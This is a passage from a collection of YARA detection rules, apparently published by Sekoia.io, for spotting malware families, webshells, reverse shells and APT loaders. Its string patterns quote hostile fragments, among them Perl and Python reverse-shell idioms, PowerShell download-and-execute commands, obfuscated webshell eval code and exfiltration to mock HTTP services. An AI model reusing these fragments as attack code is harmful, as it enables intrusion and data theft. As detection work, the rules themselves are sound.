		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "3f0ae0b35ea181b4712feeb34e866519921917179297148982e5298df9f133a9"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "setTimeout(checkUpload,"
		$ = "commChannel.addListener("
		$ = "else if(commType =="
		$ = "?dir=DOWN&method=READ&id="
		$ = "Content : base64_encode(upload_data)"
		$ = "$.post(upHttpRelayer"
		$ = "var ablyUpData = {"
		$ = "initComm();"
		$ = "function Next(arg) {"

	condition:
		3 of them
}

rule SEKOIA_Generic_Perl_Reverse_Shell : FILE
{
	meta:
		description = "Detects simple reverse shell written in Perl"
		author = "Sekoia.io"
		id = "4eb2ef0d-3ada-4566-bd82-8c75d6931acc"
		date = "2023-12-08"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_perl_reverse_shell.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "d0a23db712746bac4684d6b4508dd891caf06d72af153b1a0ab489a93edbfaf4"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "open(STDIN,\">&S\");"
		$ = "open(STDERR,\">&S\");"
		$ = "use Socket;$i="

	condition:
		filesize < 300 and all of them
}

rule SEKOIA_Keylogger_Win_Donot
{
	meta:
		description = "Detect the DoNot's keylogger malware"
		author = "Sekoia.io"
		id = "4f67dda7-da68-4496-a8b4-a8a769ddd763"
		date = "2023-03-20"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/keylogger_win_donot.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "eb935f84335e934346511b4108f70df469deef6ecaaba809c144197c04a28f64"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "iwrct2mTFAu0ew1nyqQgoaNtNo0+52R0XiTKbwy1W48Bn1b2YcNt0+tptyY6oGoAeLDGekM/yHcdikNGi8bLqkUQ8CIdkWeT3QiympOTfjs="
		$ = "ZmVwZW9kbWZ2c24ucHMuZ3h4LngweXBvdWpkYm1qcXE7YnFmVXp1LmZvb3VEcA=="

	condition:
		1 of them
}

rule SEKOIA_Apt_Kimsuky_Vbs_Powershell_Downloader : FILE
{
	meta:
		description = "Detects VBS/Powershell Downloader used by Kimsuky"
		author = "Sekoia.io"
		id = "4c9af11f-802b-4ffe-9783-90fc2ee53809"
		date = "2022-08-30"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_vbs_powershell_downloader.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "dc24ca206a3122b34be978287f907b12c809f76058fe9355bbd00b3159b0a4d4"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "& WScript.ScriptFullName &" ascii fullword
		$ = "/c schtasks /create /sc minute /mo 5 /tn"
		$ = "pOwErsHeLl -ep bypass -encodedCommand"

	condition:
		filesize < 200KB and 2 of them
}

rule SEKOIA_Apt_Susp_Apt28_Uac0063_Hta_Loader
{
	meta:
		description = "Detects some suspected APT28 HTA loader"
		author = "Sekoia.io"
		id = "8e1889c1-c6ac-4048-9d3a-99ccbbd5435f"
		date = "2024-07-25"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_susp_apt28_uac0063_hta_loader.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "332d9db35daa83c5ad226b9bf50e992713bc6a69c9ecd52a1223b81e992bc725"
		logic_hash = "494331a8088d350e4e49e67fe64041d451886e501775413f908bd9b3faa98aeb"
		score = 65
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "<HEAD><HTA:APPLICATION ID" ascii fullword
		$ = "id=service>null</span" ascii fullword
		$ = "script Language=\"VBScript.Encode" ascii fullword

	condition:
		2 of them
}

rule SEKOIA_Apt_Lazarus_Blindingcan_Rtti
{
	meta:
		description = "Detects BLINDINGCAN with RTTI"
		author = "Sekoia.io"
		id = "9a16c189-ffc1-4aa6-8582-298abaecd0ef"
		date = "2022-10-04"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_lazarus_blindingcan_rtti.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "fbec1f9a180782bf330d86facbada9af018741897c58f4ab6e0b52a1b38ae966"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = ".?AVCHTTP_Protocol@@" ascii wide fullword
		$s2 = ".?AVCFileRW@@" ascii wide fullword

	condition:
		all of them
}

rule SEKOIA_Tool_Generic_Python_Reverse_Shell_Strings : FILE
{
	meta:
		description = "Detects reverse shell"
		author = "Sekoia.io"
		id = "5b926d15-4f21-428c-a9fa-ee085a98d42b"
		date = "2024-04-16"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/tool_generic_python_reverse_shell_strings.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "bb4fcef595f4be035815f536786987ac1343727f16c0560a1cb593e854ba8f17"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "import sys,socket,os,pty;"
		$ = "[os.dup2(s.fileno(),fd) for fd in (0,1,2)]"

	condition:
		all of them and filesize < 1000
}

rule SEKOIA_Generic_Sharpshooter_Payload_1 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "82fd284a-47c2-4d29-9c80-f3affaa61a13"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_1.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "20e42042bd03bde3d0eec42f81d560896e8ec9e67ad64611dc4bc21152db3ff0"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "rc4 = function(key, str)"
		$ = "var e={},i,b=0,c,x,l=0,a,r="
		$ = "var plain = rc4("
		$ = "<script language="

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Tool_Pivotnacci_Webshell : FILE
{
	meta:
		description = "Detects pivotnacci webshell"
		author = "Sekoia.io"
		id = "729b6381-b59d-46fe-9ad4-b8b68fb0ceea"
		date = "2024-04-22"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/tool_pivotnacci_webshell.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a57792915b4c888547ebe0b08b928e4bc32b3526c98a3ccc9fca0193cedee20a"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "if (cmd == SEND_OPERATION) {"
		$ = "Response.BinaryWrite(newBuff)"
		$ = "Request.Headers.Get(ID_HEADER)"
		$ = "[$READ_BUFFER_SESSION_KEY . $connection_id]"
		$ = "extract_session_readbuf($conn_id"
		$ = "Failed connecting to target $addr:$port : $errstr"
		$ = "void handle_post(String cmd)"
		$ = "SocketChannel socketChannel = this.get_socket(socket_id"
		$ = "this.get_svc().compareTo(this.get_hostname())"

	condition:
		3 of them and filesize < 10KB
}

rule SEKOIA_Apt_Uac0154_Malicious_Html_Smuggling : FILE
{
	meta:
		description = "UAC-0154 Infection chain"
		author = "Sekoia.io"
		id = "923d11e5-6332-456d-8aff-ae7fb76193a8"
		date = "2023-10-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_uac0154_malicious_html_smuggling.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "ba37b076ac29edcb9af7792420b527b0d64e7838e0237b39afe98a817eafdf7e"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "Microsoft&reg; HTML Help Workshop 4.1"
		$ = "var a=['"
		$ = ")+b('0x"

	condition:
		all of them and filesize < 100KB
}

rule SEKOIA_Apt_Apt41_Powershell_Exfiltration_Script : FILE
{
	meta:
		description = "Detects PowerShell exfiltration script"
		author = "Sekoia.io"
		id = "9a15f845-c0af-4f1c-a033-b4f40232dc0d"
		date = "2023-11-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt41_powershell_exfiltration_script.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "0ba4118855d6bd54cbb3a35e3b5fc36484eeb1e742ed3480e6c967b078ec4881"
		score = 75
		quality = 72
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$UPLOAD_PASSPORT" ascii wide nocase
		$ = "$fileName=$singleFile.Name" ascii wide nocase
		$ = "Upload-Passport" ascii wide nocase
		$ = "$singleFile in $files" ascii wide nocase

	condition:
		filesize < 10KB and all of them
}

rule SEKOIA_Water_Sigbin_Group
{
	meta:
		description = "Detects IOCs related to the 8220 Mining group."
		author = "Sekoia.io"
		id = "c49728e8-db7e-4d83-97d2-7d56b51f8a52"
		date = "2024-06-11"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/water_sigbin_group.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "dd51945bf79e37b50d377eda3641eb32438dcb5a1c55fb4a9b66a5b5a8b5ed0d"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "Z12A3" ascii fullword
		$s2 = "FromBase64String" ascii fullword
		$s3 = "Start-Process" ascii fullword
		$s4 = "WriteAllBytes" ascii fullword

	condition:
		all of them
}

rule SEKOIA_Apt_Susp_Apt28_Uac0063_Malicious_Doc : FILE
{
	meta:
		description = "Detects some suspected APT28 document"
		author = "Sekoia.io"
		id = "2b9d597a-a6cd-49df-8938-7103342a1d06"
		date = "2024-07-25"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_susp_apt28_uac0063_malicious_doc.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "93322be0785556e627d2b09832c18e39c115e6a6fbff64b1e590e1ddcf8f6a43"
		logic_hash = "27aeadbb76dd4e670a85e8fcd1e885b69845537dd937aacc1808902e75008848"
		score = 65
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "Sub pop() : : End Sub" ascii fullword
		$ = "%localappdata%\\Temp" ascii fullword
		$ = "rthedbv" ascii fullword

	condition:
		2 of them and filesize < 1MB
}

rule SEKOIA_Weevely_Webshell_Payload : FILE
{
	meta:
		description = "Detects weevely webshell"
		author = "Sekoia.io"
		id = "f2879c6e-3d1b-41be-8b1d-4f0503fd4b29"
		date = "2024-04-22"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/weevely_webshell_payload.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "bb02ec519d77526cc81ebd7743336b333b9498f79079f7008970cf1bb51c4948"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "<?php include \""
		$s2 = ".basename(__FILE__).\""
		$s3 = ";__HALT_COMPILER(); ?>"

	condition:
		all of them and filesize < 1MB and @s1 == 0 and @s2 < @s3
}

rule SEKOIA_Loader_Fakebat_Initial_Powershell_May24 : FILE
{
	meta:
		description = "Finds FakeBat initial PowerShell script downloading and executing the next-stage payload."
		author = "Sekoia.io"
		id = "adf0e4fc-fa98-470b-9535-bd30d0bdb3aa"
		date = "2024-05-28"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/loader_fakebat_initial_powershell_may24.yar#L1-L21"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "6a699df361b0cb2baf1d0b128f795aa9918ebe11daaeb1fa49aebf9320add762"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		modification_date = "2024-06-21"
		classification = "TLP:CLEAR"

	strings:
		$str01 = "='http" wide
		$str02 = "=(iwr -Uri $" wide
		$str03 = " -UserAgent $" wide
		$str04 = " -UseBasicParsing).Content; iex $" wide

	condition:
		3 of ( $str* ) and filesize < 1KB and true
}

rule SEKOIA_Apt_Darkpink_Kamikakabot_Strings
{
	meta:
		description = "Detects KamiKakaBot strings (.NET sample of Dark Pink)"
		author = "Sekoia.io"
		id = "0f5a7d72-81c8-4fdd-aefd-136bc6d48aa5"
		date = "2023-02-22"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_darkpink_kamikakabot_strings.yar#L1-L30"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "0bc37c96b591d8edb1fd288ef874b3cc31879ce166b8734a3dd0e29644cbea55"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "Execute"
		$ = "f4869"
		$ = "getIndentifyName"
		$ = "getMessageAsync"
		$ = "requestMessageID"
		$ = "run_command"
		$ = "sendFile"
		$ = "sendMessage"
		$ = "send_brw_data"
		$ = "updateMessageID"
		$ = "update_new_token"
		$ = "update_new_xml"
		$ = {53 00 74 00 61 00 72 00 74 00 65 00 64 00 20 00 75 00 70 00 20 00 72 00 75 00 6e}
		$ = {20 00 72 00 65 00 63 00 6f 00 6e 00 6e 00 65 00 63 00 74 00 65 00 64 00 21}
		$ = {6e 00 65 00 77 00 20 00 63 00 6f 00 6e 00 6e 00 65 00 63 00 74 00 65 00 64 00 21}
		$ = {74 00 6f 00 6b 00 65 00 6e 00 20 00 75 00 70 00 64 00 61 00 74 00 65 00 20 00 73 00 75 00 63 00 63 00 65 00 73 00 73 00 21 00 21 00 21}

	condition:
		6 of them
}

rule SEKOIA_Apt_Scanbox_Framework_Not_Obfuscated : FILE
{
	meta:
		description = "Detects the non obfuscated version of ScanBox"
		author = "Sekoia.io"
		id = "4790f122-89de-4f7b-a25f-9ac7b1af8333"
		date = "2022-09-01"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_scanbox_framework_not_obfuscated.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "52779571eb4e68442542a1c4cff58d5b00a264bb567396126cd93dc4ec4eda45"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "php?m=a&data="
		$ = "php?m=p&data="
		$ = ".fun.split_data = function"
		$ = ".php?data="
		$ = ".php?m=b"
		$ = "basic.apipath"
		$ = ".info.seed ="
		$ = "loadjs ="
		$ = "info.color = screen.colorDepth"

	condition:
		5 of them and filesize < 500KB
}

rule SEKOIA_Tool_Webshell_B374K_Strings : FILE
{
	meta:
		description = "Detects b374k webshell"
		author = "Sekoia.io"
		id = "f53fc668-e1fc-4b85-b850-59aceefb6418"
		date = "2024-09-06"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/tool_webshell_b374k_strings.yar#L1-L21"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "1d27b23fceecbb9e854c41f6a8fb878e"
		hash = "71fd853a3f3efc3dc2846e866187ee59"
		hash = "187e001c32487d0d68197ddb7e7796c3"
		hash = "6eac497dfc1020a8475e95542fad197e"
		hash = "61c6a0bc15efa442853f04bb276ac96e"
		logic_hash = "b085a50d50fc1fd06d6f75397cf1fa6fa1bc4a0d18b56ed3458990f4abde0632"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$func('$x','ev'.'al'.'("
		$ = "(ba'.'se'.'64'.'_de'.'co'.'de($x)))"

	condition:
		2 of them and filesize < 1MB
}

rule SEKOIA_Apt_Badmagic_Ld_Dll_Loader_Pshscript : FILE
{
	meta:
		description = "Detects BadMagic DLL Loader powershell script"
		author = "Sekoia.io"
		id = "d4a23afc-693f-4fab-b2c4-15eecba047f7"
		date = "2023-05-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_badmagic_ld_dll_loader_pshscript.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "8482521fe1f90c008948e551df35448b870145cf8b58f3c5019cafb66bb0ae36"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$ModulePath = \"$folder_path\\$name"
		$ = "$ModuleExport ="
		$ = "start-job -ScriptBlock $ScriptBlock"
		$ = "Invoke-WebRequest -Uri"

	condition:
		all of them and filesize < 1KB
}

rule SEKOIA_Apt_Apt29_Wineloader_Malicious_Hta
{
	meta:
		description = "Detects malicious HTA used by APT29 to drop Wineloader"
		author = "Sekoia.io"
		id = "5a17d854-0564-4830-a0e5-7867b99716c2"
		date = "2024-03-25"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt29_wineloader_malicious_hta.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "efafcd00b9157b4146506bd381326f39"
		logic_hash = "0cc4692e5ff3f258c287f28030147f725d6a534c4f2f7a2a4ff49a305b7fd13d"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "<HTA:APPLICATION ID="
		$ = "var _0x"
		$ = "Date['\\x6e\\x6f\\x77']"

	condition:
		all of them
}

rule SEKOIA_Gen_Empire_Onedrive_Stager
{
	meta:
		description = "Detects the Empire OneDrive stager"
		author = "Sekoia.io"
		id = "2053416f-1f53-491e-9c70-787a04362d16"
		date = "2022-01-26"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/gen_empire_onedrive_stager.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "90b3548cd3f4f7f936da70ec95dbe0ff3c1421d40a6e8557952d28d358b7c1f1"
		score = 75
		quality = 76
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$sleep = "Start-Sleep -Seconds $(($PI -as [Int])*2)" wide ascii nocase
		$down = "wc.DownloadData" wide ascii nocase

	condition:
		$down in ( @sleep .. @sleep + 1000 )
}

rule SEKOIA_Tool_Bypassgodzilla : FILE
{
	meta:
		description = "Detects payload of BypassGodzilla"
		author = "Sekoia.io"
		id = "fa492f97-a46c-422d-a617-c503744ee22e"
		date = "2024-09-09"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/tool_bypassgodzilla.yar#L1-L38"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "571c9042c627abba19ba1d591e2083eb"
		hash = "56cfc5a876f8f55bf184be9f368b6d8a"
		hash = "d4f7ca537701aee8849c474bc4df19d1"
		hash = "e4be04331c5f447b3ca03aa637d16c85"
		hash = "905fa3b692577a086ac654ef89e8b83d"
		logic_hash = "47e52267c73209c6191910ac21bca44acac2100be96250fd5dda1f889fb03b07"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$jsp_1a = "response.getWriter().write(\""
		$jsp_1b = "\".substring("
		$jsp_2a = "response.getWriter().write(java.util.Base64/*"
		$jsp_2b = "*/.getEncoder()/*"
		$jsp_2c = ".toByteArray(),true)));"
		$asp_1 = "[\"payload\"]).CreateInstance(\"LY\");"
		$asp_2 = "\\U00000045\\U00000071\\U00000075\\U00000061\\U0000006C\\U00000073(Context);"
		$php_1 = "=(\"!\"^\"@\").'ss'.Chr(\"101\").'rs';"
		$php_2 = "*/md5/*"
		$php_3 = "*/isset($_SESSION/*"
		$php_4 = "@set_time_limit(Chr(\"48\"))"

	condition:
		(( all of ( $jsp_* ) and ( @jsp_1b- @jsp_1a < 70 ) and ( @jsp_2b- @jsp_2a < 70 ) and ( @jsp_2c - @jsp_2a < 160 ) ) or ( all of ( $asp_* ) and ( @asp_2 > @asp_1 ) ) or ( all of ( $php_* ) ) ) and filesize < 30KB and true
}

rule SEKOIA_Generic_Bat_Script_Mock_Http_Services : FILE
{
	meta:
		description = "Generic rule detecting BAT script using mock HTTP services (used by APT28)"
		author = "Sekoia.io"
		id = "1cfbe5ba-6304-476d-8308-928100a85c16"
		date = "2023-09-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_bat_script_mock_http_services.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "d34be59cfb054895381580e7852bba6b899cfb680882b7fd24a72438131c3bee"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$bat1 = "@echo off"
		$bat2 = "chcp 65001"
		$ps1 = "WebClient"
		$ps2 = "UploadString"
		$dom1 = "mockbin.org"
		$dom2 = "webhook.site"
		$dom3 = "mocky.io"
		$dom4 = "pipedream.com"

	condition:
		(1 of ( $bat* ) or 1 of ( $ps* ) ) and 1 of ( $dom* ) and filesize < 2000
}

rule SEKOIA_Koi_Powershell_Loading_Obfuscatednet
{
	meta:
		description = "Powershell script loading obfuscated .NET Koi module"
		author = "Sekoia.io"
		id = "75a7460d-cc28-470e-9841-da8e46ee0101"
		date = "2024-03-20"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/koi_powershell_loading_obfuscatednet.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "82f30c04474ea77af5169771a2c0e75ba792fd32dc559b8c29172b73ace4ef10"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "# [Net.ServicePointManager]::SecurityProtocol +='tls12'"
		$s2 = "$binary[$i] = $binary[$i] -bxor $k[$i % $k.Length]"
		$s3 = "\").Split('|')"
		$s4 = "$ep.Invoke($null, "

	condition:
		$s3 and 3 of them
}

rule SEKOIA_Loader_Win_Operationmagalenha_Vbs
{
	meta:
		description = "Finds VBS file loading the PeepingTitle backdoor"
		author = "Sekoia.io"
		id = "b1f705d1-de3e-4ce6-9bb7-0e39b6e79add"
		date = "2023-05-31"
		modified = "2024-12-19"
		reference = "https://www.sentinelone.com/labs/operation-magalenha-long-running-campaign-pursues-portuguese-credentials-and-pii/"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/loader_win_operationmagalenha_vbs.yar#L1-L39"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "bb1c48ea6a4d9f0bc04df558837f2d448b38eac920cb4030e01b915a4e442708"
		score = 75
		quality = 78
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$str01 = "'Skip to content" ascii
		$str02 = "'Search" ascii
		$str03 = "'Sign in" ascii
		$str04 = "'Sign up" ascii
		$str05 = "'Code" ascii
		$str06 = "'Terms" ascii
		$str07 = "'Privacy" ascii
		$str08 = "'Security" ascii
		$str09 = "'Status" ascii
		$str10 = "'Docs" ascii
		$str11 = "'Contact GitHub" ascii
		$str12 = "'Pricing" ascii
		$str13 = "'API" ascii
		$str14 = "'Training" ascii
		$str15 = "'Blog" ascii
		$str16 = "'About" ascii
		$vbs01 = "WScript.Sleep" ascii nocase
		$vbs02 = "Set obj" ascii nocase
		$vbs03 = "Dim obj" ascii nocase
		$vbs04 = "https://tinyurl.com" ascii nocase
		$vbs05 = "C:\\Users\\Public" ascii nocase
		$vbs06 = "CreateObject(\"WScript.Shell\")" ascii nocase
		$vbs07 = ".SaveToFile" ascii nocase

	condition:
		10 of ( $str* ) and 5 of ( $vbs* )
}

rule SEKOIA_Apt_Gamaredon_Htmlsmuggling_2024 : FILE
{
	meta:
		description = "Detects HTML Smuggling webpages of Gamaredon used in 2024"
		author = "Sekoia.io"
		id = "8fa1f80b-2261-4d63-92d8-7c360be73fe2"
		date = "2024-09-09"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_gamaredon_htmlsmuggling_2024.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "ab2807824e68d5efb4c896e1af82e693"
		hash = "926b7e65d0d61cd6ba9e085193ae8b1d"
		logic_hash = "9cd82f497fd7b82f02fec4ce1d131cd2685861c7c02aaae992e07a7d8bd30595"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "').innerHTML;window['" ascii fullword
		$ = "='at'+'ob';"
		$ = "]('*','');"
		$ = "display:none"
		$ = "0px;\" onerror=\""
		$ = "'ev'+'"
		$ = "<!DOCTYPE html PUBLIC"

	condition:
		5 of them and filesize < 1MB
}

rule SEKOIA_Apt_Badmagic_Startrevsocks_Pshscript : FILE
{
	meta:
		description = "Detects BadMagic DLL Loader powershell script"
		author = "Sekoia.io"
